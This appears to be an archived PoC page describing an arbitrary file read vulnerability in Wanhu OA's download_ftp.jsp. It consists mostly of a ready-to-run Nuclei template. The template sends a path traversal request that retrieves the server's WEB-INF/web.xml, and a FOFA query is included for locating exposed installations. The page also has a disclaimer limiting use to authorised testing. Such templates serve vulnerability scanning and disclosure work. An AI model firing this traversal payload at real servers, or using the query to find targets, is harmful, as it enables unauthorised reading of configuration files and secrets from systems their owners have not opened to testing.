---
title: 'wanhu-download-ftp-file-read: Wanhu OA download_ftp.jsp - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: Wanhu OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhu-download-ftp-file-read.yaml
biupoc_url: https://poc.biu.life/ti/MzfJrUVhuO7P9GAuobu3EBk8aasOo5-kL6VitvY10CrFUuPCzEgU9umFK3HFHvVUFJKRM0DV5j5lJfCECfditIarIUkOQ9lxieEePuEZdMdn0GSxLiK3Niwo
references:
- https://www.cnblogs.com/pursue-security/p/17677460.html
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7-ezOFFICE-download_ftp.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20download_ftp.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/wanhu/wanhu-ezoffice-download-ftp-file-read.yaml
- https://s4e.io/tools/wanhu-oa-arbitrary-file-read-scanner
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DownloadServlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
---

# wanhu-download-ftp-file-read: Wanhu OA download_ftp.jsp - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MzfJrUVhuO7P9GAuobu3EBk8aasOo5-kL6VitvY10CrFUuPCzEgU9umFK3HFHvVUFJKRM0DV5j5lJfCECfditIarIUkOQ9lxieEePuEZdMdn0GSxLiK3Niwo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wanhu OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file download vulnerability in the Wanhu OA download_ftp.jsp file. An attacker can download any file on the server through the vulnerability.

## PoC

```yaml
id: wanhu-download-ftp-file-read

info:
  name: Wanhu OA download_ftp.jsp - Arbitrary File Read
  author: SleepingBag945
  severity: high
  description: |
    There is an arbitrary file download vulnerability in the Wanhu OA download_ftp.jsp file. An attacker can download any file on the server through the vulnerability.
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20download_ftp.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/wanhu-oa-download-ftp-file-read.yaml
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="万户网络-ezOFFICE"
  tags: wanhu,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/defaultroot/download_ftp.jsp?path=/../WEB-INF/&name=aaa&FileName=web.xml"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<?xml version="
          - "web-app"
          - "display-name"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100fa999ed18f22ca3686b9edf82561d890bab6dd22e8d129ab92e00923b517e00002207a390db2b1a5f23e2f28a7a17ef990a6c76756c229baac4ee415eff15a39850a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wanhu-download-ftp-file-read-wanhu-oa-download-ftp-jsp-arbitrary-file-read.yaml`](../../pocs/2025/2025_wanhu-download-ftp-file-read-wanhu-oa-download-ftp-jsp-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhu-download-ftp-file-read.yaml
- https://www.cnblogs.com/pursue-security/p/17677460.html
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7-ezOFFICE-download_ftp.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20download_ftp.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/wanhu/wanhu-ezoffice-download-ftp-file-read.yaml
- https://s4e.io/tools/wanhu-oa-arbitrary-file-read-scanner
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DownloadServlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
